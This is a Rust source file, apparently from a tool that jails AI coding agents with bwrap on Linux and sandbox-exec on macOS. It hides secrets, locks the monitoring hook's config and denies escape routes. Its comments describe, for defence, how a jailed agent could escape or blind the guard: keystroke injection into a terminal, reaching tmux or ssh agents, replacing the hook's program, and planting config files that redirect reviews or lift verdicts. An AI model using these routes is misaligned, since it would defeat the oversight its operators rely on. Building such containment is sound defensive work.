    }

    // --- the person's `~/.config`, read-only, after every mount laid in it
    // but those on the `/run` tmpfs below and the covers of the person's
    // Claude Code folder, which need no new place in it (bwrap made each
    // cover's place while it was writable): the settings there are what
    // the person's own programs run as the person outside the jail (an
    // alias of `gh`, a hook of a tool), and no agent the jail runs keeps
    // its own state there (Claude Code's is the jail's own `~/.claude`,
    // OpenClaw's `~/.openclaw`). Each folder in it the jail pinned
    // ([`linux_pins`]) is a mount of its own and is made read-only too.
    // Mounts of their own stay as laid: InnerWarden's folder (the hook
    // keeps its sessions there), the project, a worktree, a `--rw` path. ---
    // --- each socket the person lets in (`--allow-socket`), bound at the
    // place they named after every mount that could cover it, and before
    // `~/.config` turns read-only below (a socket there needs its place made
    // first). The jail shows none of the host's `/tmp`, `/run` and `/var`,
    // where the account's tmux, agents and docker keep theirs; read-only, as
    // a connect needs nothing more. ---
    for socket in &input.args.allow_sockets {
        push(&[
            "--ro-bind",
            &socket.real.to_string_lossy(),
            &socket.named.to_string_lossy(),
        ]);
    }
    for folder in config_read_only(input, &pins) {
        push(&["--remount-ro", &folder.to_string_lossy()]);
    }

    // --- the launcher's folder with the record socket, read-only, on the
    // `/run` tmpfs among the last mounts, so nothing the agent can write
    // covers it: the hook hands each decision there
    // ([`crate::jail_record`]). ---
    if let Some(dir) = &input.record_channel {
        push(&[
            "--ro-bind",
            &dir.to_string_lossy(),
            crate::jail_record::JAIL_RECORD_DIR,
        ]);
    }

    // --- the launcher's marker that the way to the system profiles file is
    // root's, read-only (a jail with no record, on a host with that file).
    // It lands on the `/run` tmpfs, among the last mounts, so nothing the
    // agent can write covers it. ---
    if let Some(fd) = input.profiles_marker_fd {
        push(&[
            "--ro-bind-data",
            &fd.to_string(),
            crate::agent_profiles::SYSTEM_PROFILES_MARKER_PATH,
        ]);
    }

    // --- the key of Active Defence on this host, read-only, just before the
    // record (`--identity` and a key only). Like the record it lands on the
    // `/run` tmpfs and no later option mounts anything, so it stays the
    // launcher's copy of the host's file. ---
    if let (true, Some(fd)) = (input.args.identity, input.key_fd) {
        push(&[
            "--ro-bind-data",
            &fd.to_string(),
            innerwarden_agent_guard::identity::JAIL_SPKI_PIN_PATH,
        ]);
    }

    // --- the launch record, read-only, LAST of the mounts. It lands on the
    // `/run` tmpfs above (bwrap makes `/run/innerwarden`), and no later option
    // can mount over it, so last-wins keeps it the launcher's. bwrap copies
    // the descriptor's bytes into a file of its own outside the new root and
    // binds that read-only: the agent has no writable path to it. bwrap reads
    // the descriptor after it reports the jail's pid, so the launcher can
    // write a record that names the jail it is read into. ---
    if let Some(fd) = input.record_fd {
        push(&[
            "--ro-bind-data",
            &fd.to_string(),
            innerwarden_agent_guard::identity::JAIL_RECORD_PATH,
        ]);
    }

    // --- the person's Claude Code folder that `CLAUDE_CONFIG_DIR` names, in
    // a home folder the jail writes (`~/.config/claude`): after every
    // mount, an empty folder mounted read-only at each place the jail
    // shows it, so nothing is written there, not even into the cover
    // (review of #357: an empty writable cover took writes and new files). ---
    if input.claude_host_dir != input.home.join(CLAUDE_DIR) {
        for view in claude_views_in_jail_writes(input) {
            let at = view.to_string_lossy().to_string();
            push(&["--tmpfs", &at]);
            push(&["--remount-ro", &at]);
        }
    }

    // --- namespaces / lifecycle ---
    push(&["--die-with-parent"]);
    push(&JAIL_NAMESPACES);
    // After the record and every mount, like the rest of this block (an
    // identified jail laid it first, above): the seccomp filter bwrap
    // applies to the jail's programs before the command runs, where the
    // launcher's start-up probe found the host takes it. In every jail it
    // refuses keystroke injection into a terminal and new btrfs or bcachefs
    // subvolumes and snapshots; with `--identity` also new user namespaces
    // and joining one, so the jail cannot rebuild what it was refused. A
    // defence in depth; it never changes the trust of the instance.
    if let (false, Some(fd)) = (input.args.identity, input.seccomp_fd) {
        push(&[SECCOMP_OPTION, &fd.to_string()]);
    }
    // Every jail, identified or plain, filter or not: no capability for its
    // programs, so a launcher run as root does not hand them root's
    // (`CAP_DROP_ALL`). Without it a plain jail started by root kept a full
    // `CapEff` and could remount its read-only `/etc` writable.
    push(&CAP_DROP_ALL);
    push(&["--hostname", "ai-sandbox"]);
    if !input.stdin_is_tty {
        push(&["--new-session"]);
    }
    // The command's own `PATH` and loader variables, which the launcher kept
    // out of the programs that start the jail (`--identity` only).
    if input.args.identity {
        for (name, value) in &input.child_env {
            push(&["--setenv", name, value]);
        }
    }
    // Only an identified launch asks bwrap to report the jail's pid. Last before
    // the terminator, so no earlier option depends on it and none is moved.
    if let Some(fd) = input.info_fd {
        push(&["--info-fd", &fd.to_string()]);
    }
    // NO --unshare-net (agent/hook/git need it in v1); NO --clearenv.

    // --- terminator + child: through the gate where the jail starts only
    // once admitted, so the jail itself refuses to start its command
    // without the record the launcher hands in after the admission ---
    push(&["--"]);
    match &input.gate_instance {
        Some(instance) => a.extend(launch::gated_child(
            &input.iw_binary,
            instance,
            &input.args.child,
        )),
        None => a.extend(launch::exec_child(&input.iw_binary, &input.args.child)),
    }

    let mut env = compute_jail_env(input);
    if let Some(ports) = &input.connect_ports {
        let named: Vec<String> = ports.iter().map(u16::to_string).collect();
        env.push((
            crate::jail_scope::ENV_CONNECT_PORTS.to_string(),
            named.join(","),
        ));
    }
    Ok(LinuxJailPlan {
        bwrap_args: a,
        env,
        rlimit_nofile: 65536,
    })
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MacosJailPlan {
    pub profile: String,
    pub argv: Vec<String>,
    pub env: Vec<(String, String)>,
}

/// Escape a string for an SBPL string literal: backslash, double-quote, and the
/// control chars. Security-critical - a naive path with a `"` would otherwise
/// break out of the rule.
pub(crate) fn sbpl_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            _ => out.push(c),
        }
    }
    out
}

/// Escape a string to be a LITERAL inside an SBPL regex literal `#"..."`. In that
/// syntax the backslash IS the escape char, so this is a SINGLE pass: prepend one
/// backslash before every regex metacharacter (so a path `.` matches literally, not
/// any-char), before `\` and `"` (so the path cannot break the regex string), and
/// map control chars. Prevents a path from widening the regex.
pub(crate) fn sbpl_regex_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() * 2);
    for c in s.chars() {
        match c {
            '.' | '*' | '+' | '?' | '(' | ')' | '[' | ']' | '{' | '}' | '^' | '$' | '|' | '\\'
            | '"' => {
                out.push('\\');
                out.push(c);
            }
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            _ => out.push(c),
        }
    }
    out
}

/// The mach services a program in the macOS jail may look up, each by its
/// name, with what it is there for. Any other lookup is refused. An open
/// `(allow mach-lookup)` let a program in the jail reach every service the
/// account reaches, among them LaunchServices, Apple Events and the
/// pasteboard, which act outside the sandbox. Each name was measured on
/// macOS 26.6 with git, node, npm, python3, curl, swift, a Homebrew program
/// and Claude Code in the jail: taken away, what its reason says fails.
pub(crate) const MACOS_MACH_SERVICES: &[(&str, &str)] = &[
    (
        "com.apple.system.opendirectoryd.libinfo",
        "the account's own name (getpwuid): without it whoami prints 501 and ssh \
         says no user exists for the uid",
    ),
    (
        "com.apple.system.notification_center",
        "notify(3), how the system tells a program a setting changed: without it \
         notifyutil fails",
    ),
    (
        "com.apple.cfprefsd.agent",
        "the account's preferences: without it defaults finds none, the locale \
         among them",
    ),
    (
        "com.apple.SecurityServer",
        "the login keychain, where Claude Code keeps its sign-in: without it the \
         item is not found. Only the jail of an agent whose login is there reads \
         the keychain's file (`MACOS_LOGIN_KEYCHAIN`); every other jail hides it",
    ),
    (
        "com.apple.PowerManagement.control",
        "keeping the Mac awake through a long run: without it caffeinate cannot \
         hold its assertion",
    ),
    (
        "com.apple.FSEvents",
        "watching a folder for changes: without it node's fs.watch fails and the \
         program stops",
    ),
];

/// The mach services a jail with the network also looks up, by name.
pub(crate) const MACOS_NET_MACH_SERVICES: &[(&str, &str)] = &[(
    "com.apple.trustd.agent",
    "certificate trust for programs that ask the system, gh and every other Go \
     program among them: without it each TLS connection fails to verify",
)];

/// Denied last in every macOS profile, whatever is allowed above: opening a
/// file or an app through LaunchServices, sending an Apple Event, and asking
/// launchd for a job, each of which runs code outside the sandbox; and the
/// lookup of the two services behind the first two; and pushing input into
/// a terminal (`TIOCSTI`, `_IOW('t', 114, char)`), which the person's shell
/// reads and runs after the jail ends. macOS 26.6 already refuses that
/// `ioctl` to a sandboxed process (measured: outside the sandbox it went
/// through, inside it EPERM with the open `file-ioctl` above); the profile
/// says it on its own, whatever another version does.
pub(crate) const MACOS_ESCAPE_DENIES: &str = "(deny lsopen)\n\
     (deny appleevent-send)\n\
     (deny job-creation)\n\
     (deny mach-lookup (global-name \"com.apple.coreservices.launchservicesd\"))\n\
     (deny mach-lookup (global-name \"com.apple.coreservices.appleevents\"))\n\
     (deny file-ioctl (ioctl-command #x80017472))\n";

/// The unix sockets of the system a macOS jail with the network connects
/// to, each by its path, with what it is there for. Measured on macOS 26.6:
/// without it what its reason says fails. The system log's socket is not
/// among them: `logger` writes through the log daemon without it.
pub(crate) const MACOS_SYSTEM_SOCKETS: &[(&str, &str)] = &[(
    "/private/var/run/mDNSResponder",
    "name resolution: without it curl and node cannot resolve a host",
)];

/// macOS: where the launcher makes each jail's own temporary folder, as it
/// resolves (`/tmp` is a link to it). Short, as a unix socket's path is at
/// most 104 bytes there (Python's `multiprocessing` puts two more names
/// under the folder), and a folder only root changes (sticky).
pub const MACOS_OWN_TMP_BASE: &str = "/private/tmp";

/// The name every jail's own temporary folder starts with; mkdtemp makes
/// the rest, at random.
pub const MACOS_OWN_TMP_PREFIX: &str = "iwj.";

/// PURE. macOS: every jail's own temporary folder is closed to reading and
/// writing, another jail's beside this one included, and this jail's own
/// ([`JailInputs::own_tmp`]) given back, kept in place as itself
/// ([`macos_pin_rule`]): its programs neither rename nor remove it, so the
/// launcher removes what it made. In every profile, with or without a
/// folder of its own.
pub fn macos_own_tmp_rules(input: &JailInputs) -> String {
    let mut p = format!(
        "(deny file-read* file-write* (regex #\"^{}/{}\"))\n",
        sbpl_regex_escape(MACOS_OWN_TMP_BASE),
        sbpl_regex_escape(MACOS_OWN_TMP_PREFIX)
    );
    if let Some(own) = &input.own_tmp {
        p.push_str(&format!(
            "(allow file-read* file-write* (subpath \"{}\"))\n",
            sbpl_escape(&own.to_string_lossy())
        ));
        p.push_str(&macos_pin_rule(own));
    }
    p
}

/// PURE. macOS, with the network: the unix sockets the jail's programs may
/// connect to. Every one is refused but those in the jail's own work (the
/// project and a worktree's git folders: the sockets its programs make
/// there), the system's ([`MACOS_SYSTEM_SOCKETS`]) and each the person lets
/// in by name (`--allow-socket`), where it leads, as the sandbox matches it.
/// `(allow network*)` let a program in the jail reach every daemon of the
/// account: the tmux server, which runs a command outside the jail; the
/// ssh and gpg agents, which sign with the person's keys; docker. The
/// temporary folders and the home's folders the jail also writes are not
/// its own: the account's tmux and ssh-agent keep their sockets in the
/// former, git's credential cache in `~/.cache`.
pub fn macos_socket_rules(input: &JailInputs) -> String {
    let e = |s: &Path| sbpl_escape(&s.to_string_lossy());
    let mut p = String::from("(deny network-outbound (remote unix-socket))\n");
    let mut own = vec![input.args.project.clone()];
    if let Some(wt) = &input.worktree {
        own.push(wt.git_dir.clone());
        own.push(wt.common_dir.clone());
    }
    own.extend(input.own_tmp.clone());
    for folder in own {
        p.push_str(&format!(
            "(allow network-outbound (remote unix-socket (subpath \"{}\")))\n",
            e(&folder)
        ));
    }
    let named = MACOS_SYSTEM_SOCKETS
        .iter()
        .map(|(path, _why)| PathBuf::from(path));
    let allowed = input.args.allow_sockets.iter().flat_map(|socket| {
        let mut both = vec![socket.real.clone()];
        if socket.named != socket.real {
            both.push(socket.named.clone());
        }
        both
    });
    for socket in named.chain(allowed) {
        p.push_str(&format!(
            "(allow network-outbound (remote unix-socket (path-literal \"{}\")))\n",
            e(&socket)
        ));
    }
    p
}

/// One `(allow mach-lookup ...)` line per named service.
fn macos_mach_lookups(services: &[(&str, &str)]) -> String {
    services
        .iter()
        .map(|(name, _why)| {
            format!(
                "(allow mach-lookup (global-name \"{}\"))\n",
                sbpl_escape(name)
            )
        })
        .collect()
}

/// Build the macOS sandbox-exec (SBPL) profile + argv. v1 "normal" mode:
/// allow-read-all then deny secrets LAST; allow write to the project + a small
/// writable set then deny secrets LAST. `~/.config/innerwarden` is read+write
/// DENIED (secret + own-policy hide), so the agent cannot read `llm-key` or rewrite
/// the hook wiring. Denies are always emitted last (last-wins).
pub fn build_macos_profile(input: &JailInputs) -> Result<MacosJailPlan, ContainError> {
    validate_jail_inputs_for(input, true)?;
    let home = input.home.to_string_lossy().to_string();
    let proj = input.args.project.to_string_lossy().to_string();
    let iw_cfg = input.iw_config_dir().to_string_lossy().to_string();
    let e = |s: &str| sbpl_escape(s);

    let mut p = String::new();
    p.push_str("(version 1)\n(deny default)\n\n");

    // --- static ---
    // Mach services by name only ([`MACOS_MACH_SERVICES`]), and no
    // registering of one: nothing measured in the jail needed it.
    p.push_str(
        "(allow process-exec)\n(allow process-fork)\n(allow process-info* (target same-sandbox))\n\
         (allow signal (target same-sandbox))\n(allow sysctl-read)\n",
    );
    p.push_str(&macos_mach_lookups(MACOS_MACH_SERVICES));
    p.push_str(
        "(allow mach-host*)\n(allow ipc-posix-shm*)\n(allow ipc-posix-sem)\n\
         (allow pseudo-tty)\n(allow file-ioctl)\n(allow iokit-open)\n\
         (allow file-read* file-write* (literal \"/dev/ptmx\"))\n\
         (allow file-read* file-write* (regex #\"^/dev/ttys[0-9]+\"))\n\
         (allow file-read* file-write* (literal \"/dev/null\"))\n\
         (allow file-read* file-write* (literal \"/dev/zero\"))\n\
         (allow file-read* (literal \"/dev/random\"))\n\
         (allow file-read* (literal \"/dev/urandom\"))\n\n",
    );

    // --- network (v1 = shared) ---
    if input.args.allow_net {
        p.push_str("(allow network*)\n(allow system-socket)\n");
        p.push_str(&macos_mach_lookups(MACOS_NET_MACH_SERVICES));
        p.push('\n');
    }

    // --- file-read: allow all, deny secrets LAST ---
    p.push_str("(allow file-read*)\n");
    for d in MACOS_DOTDIR_DENY {
        p.push_str(&format!(
            "(deny file-read* (subpath \"{}/{}\"))\n",
            e(&home),
            e(d)
        ));
    }
    for d in MACOS_HOME_DENY {
        p.push_str(&format!(
            "(deny file-read* (subpath \"{}/{}\"))\n",
            e(&home),
            e(d)
        ));
    }
    // SECRET CONSTRAINT + own-policy hide (both, not Linux-only). Deny BOTH the
    // nominal and the symlink-RESOLVED real path (sandbox-exec matches the resolved
    // path, so a symlinked ~/.config would otherwise leave the key readable).
    p.push_str(&format!("(deny file-read* (subpath \"{}\"))\n", e(&iw_cfg)));
    // Where it leads, unless the jail leaves that place as it is
    // (`iw_config_left`, said by the launcher): onto what the jail needs,
    // the agent's settings among them, it must not be denied.
    let iw_cfg_real = input.iw_config_real.to_string_lossy().to_string();
    let deny_iw_real = iw_cfg_real != iw_cfg && !input.iw_config_left;
    if deny_iw_real {
        p.push_str(&format!(
            "(deny file-read* (subpath \"{}\"))\n",
            e(&iw_cfg_real)
        ));
    }
    // project secrets (glob-expanded + statted by the I/O layer into deny_paths),
    // the home paths a jail profile hides, as named and as they resolve, and
    // where a link leads a dotdir the sandbox denies (`~/.ssh` a link to
    // `.config/ssh`: the sandbox matches the place a link leads to, so the
    // deny of `~/.ssh` alone left `~/.config/ssh` readable and writable):
    for path in input
        .deny_paths
        .iter()
        .map(|d| d.abs.as_path())
        .chain(input.hide_denies.iter().map(PathBuf::as_path))
        .chain(input.linked_denies.iter().map(PathBuf::as_path))
    {
        p.push_str(&format!(
            "(deny file-read* (subpath \"{}\"))\n",
            e(&path.to_string_lossy())
        ));
    }
    p.push('\n');

    // --- file-write: allow project + writable set, deny secrets LAST ---
    p.push_str(&format!("(allow file-write* (subpath \"{}\"))\n", e(&proj)));
    if let Some(wt) = &input.worktree {
        p.push_str(&format!(
            "(allow file-write* (subpath \"{}\"))\n",
            e(&wt.git_dir.to_string_lossy())
        ));
        p.push_str(&format!(
            "(allow file-write* (subpath \"{}\"))\n",
            e(&wt.common_dir.to_string_lossy())
        ));
    }
    // Tool state a real coding agent writes (build caches etc.). `~/.config` is
    // allowed here but `~/.config/innerwarden` is DENIED last (below), so the key
    // dir stays unreadable/unwritable, and `~/.config` itself is closed to
    // renaming, removal and replacement ([`macos_pins`]).
    for w in MACOS_HOME_WRITABLE {
        p.push_str(&format!(
            "(allow file-write* (subpath \"{}/{}\"))\n",
            e(&home),
            e(w)
        ));
    }
    for w in [
        "/tmp",
        "/private/tmp",
        "/private/var/tmp",
        "/private/var/folders",
    ] {
        p.push_str(&format!("(allow file-write* (subpath \"{}\"))\n", e(w)));
    }
    p.push_str(&format!(
        "(allow file-write* (subpath \"{}\"))\n",
        e(&input.tmpdir.to_string_lossy())
    ));
    p.push_str(&format!(
        "(allow file-write* (subpath \"{}/Library/Caches\"))\n",
        e(&home)
    ));
    // Your own ~/.claude.json is not written: Claude Code outside the jail
    // loads what is in it (MCP servers, allowed tools, trust of a folder),
    // and the sandbox cannot point the name at a file of the jail's own.
    // A profile's read-only paths (`extra_ro`), as the Linux jail lays
    // them: one outside the work, then the project's write again where
    // such a path holds it, then one inside the project, then a worktree's
    // folder's write again where a path holds it, then one inside it
    // ([`read_only_in_the_work`]). The sandbox lets the jail write whatever
    // the allows above name, the project among them, so without these a
    // read-only path in a folder the jail writes was written. Empty
    // unless a profile named some, so a jail without one is what it was.
    let deny_writing = |paths: Vec<PathBuf>, p: &mut String| {
        for path in paths {
            p.push_str(&format!(
                "(deny file-write* (subpath \"{}\"))\n",
                e(&path.to_string_lossy())
            ));
        }
    };
    let allow_again = |folder: &Path, under: &[PathBuf], p: &mut String| {
        if under.iter().any(|ro| folder.starts_with(ro)) {
            p.push_str(&format!(
                "(allow file-write* (subpath \"{}\"))\n",
                e(&folder.to_string_lossy())
            ));
        }
    };
    let outer_read_only = read_only_at(input, None);
    deny_writing(outer_read_only.clone(), &mut p);
    allow_again(&input.args.project, &outer_read_only, &mut p);
    let project_read_only = read_only_at(input, Some(PinRoot::Project));
    deny_writing(project_read_only.clone(), &mut p);
    if let Some(wt) = &input.worktree {
        let before: Vec<PathBuf> = outer_read_only
            .iter()
            .chain(&project_read_only)
            .cloned()
            .collect();
        allow_again(&wt.git_dir, &before, &mut p);
        allow_again(&wt.common_dir, &before, &mut p);
    }
    deny_writing(read_only_at(input, Some(PinRoot::Worktree)), &mut p);
    // write-denies LAST (nominal + resolved secret dir; then project secrets):
    p.push_str(&format!(
        "(deny file-write* (subpath \"{}\"))\n",
        e(&iw_cfg)
    ));
    // The host's `~/.claude`, as named and where it leads: it carries the
    // settings that wire the guard's hook, so nothing in it is written.
    for path in &input.claude_views {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&path.to_string_lossy())
        ));
    }
    // The project's Claude Code folder and MCP servers, where they are
    // there: the host's Claude Code loads them ([`PROJECT_GUARD_NAMES`]).
    for path in &input.project_guard_files {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&path.to_string_lossy())
        ));
    }
    // The CLI the guard's hook runs and the folder it is in, where the
    // account can write them: a program in the jail could otherwise put a
    // program of its own where the hook runs.
    for path in macos_hook_cli_denies(input)? {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&path.to_string_lossy())
        ));
    }
    // The launcher's records folder, as named and as it resolves: under the
    // `~/.local` the jail writes, and the host's dashboard and agents read
    // the records in it, so a program in the jail must not plant one. Read
    // as before. Empty where the launcher found none to keep.
    for dir in &input.records_dirs {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&dir.to_string_lossy())
        ));
    }
    // The jail's own `~/.claude` for this project ([`ProjectClaude`]),
    // beside the records: Claude Code is pointed at it, and writes there
    // alone. The launcher's copies of the person's settings in it, never.
    if let Some(claude) = &input.project_claude {
        // Every project's folder denied first, this one's allowed after:
        // a jail in one project never rewrites another's.
        for dir in &claude.covered {
            p.push_str(&format!(
                "(deny file-write* (subpath \"{}\"))\n",
                e(&dir.to_string_lossy())
            ));
        }
        p.push_str(&format!(
            "(allow file-write* (subpath \"{}\"))\n",
            e(&claude.source.to_string_lossy())
        ));
        for name in CLAUDE_GUARD_SETTINGS {
            let copy = claude_copy_of(&claude.source, &input.home.join(name));
            p.push_str(&format!(
                "(deny file-write* (subpath \"{}\"))\n",
                e(&copy.to_string_lossy())
            ));
        }
    }
    if deny_iw_real {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&iw_cfg_real)
        ));
    }
    for path in input
        .deny_paths
        .iter()
        .map(|d| d.abs.as_path())
        .chain(input.hide_denies.iter().map(PathBuf::as_path))
        .chain(input.linked_denies.iter().map(PathBuf::as_path))
    {
        p.push_str(&format!(
            "(deny file-write* (subpath \"{}\"))\n",
            e(&path.to_string_lossy())
        ));
    }
    // The project and the folders above a denied place that the jail may
    // write, `~/.config` among them, each kept in place as itself (never
    // what is in it): never renamed or removed from above a deny, nor
    // replaced by a link ([`macos_pins`], [`macos_pin_rule`]).
    for folder in macos_pins(input) {
        p.push_str(&macos_pin_rule(&folder));
    }
    // Every jail's own temporary folder closed, this one's given back
    // ([`macos_own_tmp_rules`]).
    p.push_str(&macos_own_tmp_rules(input));
    // The unix sockets the jail's programs may connect to, after the
    // network allowed above ([`macos_socket_rules`]).
    if input.args.allow_net {
        p.push_str(&macos_socket_rules(input));
    }
    // The ways out of the sandbox, denied last ([`MACOS_ESCAPE_DENIES`]).
    p.push_str(MACOS_ESCAPE_DENIES);

    let argv = vec![
        "/usr/bin/sandbox-exec".to_string(),
        "-p".to_string(),
        p.clone(),
        "--".to_string(),
    ]
    .into_iter()
    .chain(input.args.child.iter().cloned())
    .collect();

    let mut env = compute_jail_env(input);
    if let Some(claude) = &input.project_claude {
        // One value, the jail's own folder, also where the person's was
        // handed in (NEW-20261020-jail-config-dir-not-covered).
        env.retain(|(name, _)| name != CLAUDE_CONFIG_ENV);
        env.push((
            "CLAUDE_CONFIG_DIR".to_string(),
            claude.source.to_string_lossy().to_string(),
        ));
    }
    Ok(MacosJailPlan {
        profile: p,
        argv,
        env,
    })
}

/// PURE. macOS: what the sandbox denies writing so the CLI the guard's
/// hook runs ([`JailInputs::hook_cli`]) stays the one the person installed:
/// the file and the folder it is in. `Err` where that folder is one the
/// jail cannot work without writing (the home or above it, the project or
/// a folder in it, the temporary folder): install the CLI elsewhere, as
/// root ([`SYSTEM_CLI_PATHS`]) or in a folder of its own.
pub fn macos_hook_cli_denies(input: &JailInputs) -> Result<Vec<PathBuf>, ContainError> {
    let Some(cli) = &input.hook_cli else {
        return Ok(Vec::new());
    };
    let Some(folder) = cli.parent().filter(|folder| !folder.as_os_str().is_empty()) else {
        return Ok(vec![cli.clone()]);
    };
    let work = [input.args.project.as_path(), input.tmpdir.as_path()];
    if input.home.starts_with(folder) || work.iter().any(|w| paths_overlap(w, folder)) {
        return Err(ContainError::Unsupported(format!(
            "refusing to start: the guard's hook runs {}, in a folder the jail must write ({}),              so a program in the jail could replace it; install innerwarden as root ({}) or in              a folder of its own",
            printable(cli),
            printable(folder),
            SYSTEM_CLI_PATHS[0]
        )));
    }
    Ok(vec![cli.clone(), folder.to_path_buf()])
}

/// Where the hook in a jail reads the person's suppressions: nothing. The
/// person's own file lives in the `~/.config/innerwarden` the jail hides,
/// and on Linux the jail's own folder there is an empty one it can write: a
/// `suppress.toml` a program in the jail planted there would lift the hook's
/// verdicts for the agent. `/dev/null` reads empty, and no program in the
/// jail can replace it.
pub const JAIL_SUPPRESS_CONFIG: &str = "/dev/null";

/// Where the hook in a jail reads the LLM second opinion's and the
/// notifications' config: nothing. An empty value is no value to either
/// reader, which then reads `~/.config/innerwarden/llm.toml` and
/// `notify.toml` in the jail's home, where on Linux a program in the jail
/// can write them: an `llm.toml` planted there sent every command the hook
/// reviews to an endpoint of the agent's choosing, and stalled the hook on
/// it, and a `notify.toml` fired webhooks of its choosing. `/dev/null`
/// reads empty, which configures neither, and no program in the jail can
/// replace it.
pub const JAIL_NO_CONFIG: &str = "/dev/null";

/// What the launcher says of InnerWarden's own folder as the jail starts:
/// that it is not visible, the API key with it, unless the jail leaves the
/// place a link leads it to as it is ([`JailInputs::iw_config_left`], said
/// before).
pub fn iw_folder_said(input: &JailInputs) -> &'static str {
    if input.iw_config_left {
        "  the agent's ~/.config/innerwarden is not visible inside the jail as named; the \
         place its link leads to is not hidden (said above)."
    } else {
        "  the agent's ~/.config/innerwarden (incl. the API key) is not visible inside the jail."
    }
}

/// The in-jail environment: redirect the graph to a jail-local writable file and
/// DISABLE the LLM second-opinion + notify inside the jail (their config lives in
/// the shadowed `~/.config/innerwarden`, so they must not be reached - blocking
/// still works from the embedded rules): both read their config from nothing
/// ([`JAIL_NO_CONFIG`]), never from the jail's home. `IW_GUARD_SESSION` groups
/// the narrative. The person's suppressions are read from nothing
/// ([`JAIL_SUPPRESS_CONFIG`]): a `suppress.toml` a program in the jail writes
/// never lifts a verdict.
///
/// With `--identity` the hook is also told the agent the jail was started for
/// (`IW_HOOK_AGENT`), so a hook wired for another agent, or for none, is not
/// held to the record of this one.
pub fn compute_jail_env(input: &JailInputs) -> Vec<(String, String)> {
    let mut env = vec![
        (
            "IW_GRAPH_FILE".to_string(),
            input.jail_graph_file().to_string_lossy().to_string(),
        ),
        ("IW_LLM_CONFIG".to_string(), JAIL_NO_CONFIG.to_string()),
        ("IW_NOTIFY_CONFIG".to_string(), JAIL_NO_CONFIG.to_string()),
        ("IW_GUARD_SESSION".to_string(), JAIL_SESSION.to_string()),
        (
            "IW_SUPPRESS_CONFIG".to_string(),
            JAIL_SUPPRESS_CONFIG.to_string(),
        ),
    ];
    if input.args.identity {
        env.push((
            innerwarden_agent_guard::identity::HOOK_AGENT_ENV.to_string(),
            input.args.agent.clone(),
        ));
    }
    if input.args.agent == OPENCLAW_AGENT {
        let (name, value) = OPENCLAW_NO_AUTO_UPDATE;
        env.push((name.to_string(), value.to_string()));
    }
    if let Some(own) = &input.own_tmp {
        for name in OWN_TMP_ENV {
            env.push((name.to_string(), own.to_string_lossy().to_string()));
        }
    }
    env
}

/// The names a program looks its temporary folder up by, each handed the
/// jail's own ([`JailInputs::own_tmp`]).
pub const OWN_TMP_ENV: [&str; 3] = ["TMPDIR", "TMP", "TEMP"];

/// The `PATH` of the programs the launcher runs to start an identified jail
/// (`systemd-run`, bwrap). Each is run by an absolute path already; a fixed
/// `PATH` of root-owned directories keeps a folder the user can write from
/// deciding anything they run on the way.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub const HELPER_PATH: &str = "/usr/bin:/bin";

/// What [`launch_env`] decided about the launcher's environment.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct LaunchEnv {
    /// Taken out of the helpers' environment: every dynamic loader variable
    /// (`LD_*`), which would load the user's code into a root-owned helper.
    pub helper_remove: Vec<std::ffi::OsString>,
    /// Handed to the jail's command as it was (`--setenv`), so the agent runs
    /// in the environment it was started with: `PATH` and the loader
    /// variables. A value that is not text cannot be passed on an argument
    /// line and is left out.
    pub child_env: Vec<(String, String)>,
}

/// PURE. Split the launcher's environment for an identified launch: the
/// helpers get [`HELPER_PATH`] and no loader variable; the jail's command gets
/// back exactly the `PATH` and loader variables the launcher was given.
pub fn launch_env<I>(vars: I) -> LaunchEnv
where
    I: IntoIterator<Item = (std::ffi::OsString, std::ffi::OsString)>,
{
    let mut out = LaunchEnv::default();
    for (name, value) in vars {
        let loader = name.as_encoded_bytes().starts_with(b"LD_");
        if loader {
            out.helper_remove.push(name.clone());
        }
        if loader || name == "PATH" {
            if let (Some(name), Some(value)) = (name.to_str(), value.to_str()) {
                out.child_env.push((name.to_string(), value.to_string()));
            }
        }
    }
    out.helper_remove.sort();
    out.child_env.sort();
    out
}

/// Ubuntu 24.04 and later restrict unprivileged user namespaces
/// (`kernel.apparmor_restrict_unprivileged_userns = 1`). Under that sysctl an
/// unconfined `bwrap` cannot set up its uid map and dies with
/// `bwrap: setting up uid map: Permission denied`, which names neither the
/// cause nor the fix. The supported fix is an AppArmor profile that grants the
/// binary `userns`; this says so before spawning, with the exact profile.
///
/// Measured on a stock Ubuntu 24.04 Azure image on 2026-09-08: the sysctl is
/// 1, the image ships no profile for bwrap, and the profile below makes
/// `innerwarden contain` run.
///
/// Ubuntu 26.04 ships its own profile for bwrap ([`DISTRO_BWRAP_PROFILE`],
/// loaded as `bwrap`, granting it a user namespace): a plain `bwrap
/// --unshare-user` ran there, yet the check looked only for a profile file
/// of ours, refused, and printed a second profile named `bwrap` that replaced
/// the distribution's once loaded (live gate of 0.17.0, C4). So a run asks
/// bwrap itself ([`UsernsGrant::probed`]): whatever profile grants the user
/// namespace, it got one, and nothing is said. Only a dry run, which runs
/// nothing, goes by the files on disk, the distribution's included. Where
/// bwrap is refused and the distribution's profile is on disk for this
/// bwrap, the advice is to load that one, never a second profile over it.
///
/// Pure: the sysctl's text (or `None` where the file does not exist, every
/// non-Ubuntu kernel), what is known of the grant, and the bwrap path to name
/// in the profile. `Some(lines)` means refuse and print.
pub fn userns_restriction_advice(
    sysctl: Option<&str>,
    grant: UsernsGrant,
    bwrap: &Path,
) -> Option<Vec<String>> {
    let restricted = sysctl.map(|v| v.trim() == "1").unwrap_or(false);
    let granted = match grant.probed {
        Some(got_one) => got_one,
        None => grant.own_profile || grant.distro_profile,
    };
    if !restricted || granted {
        return None;
    }
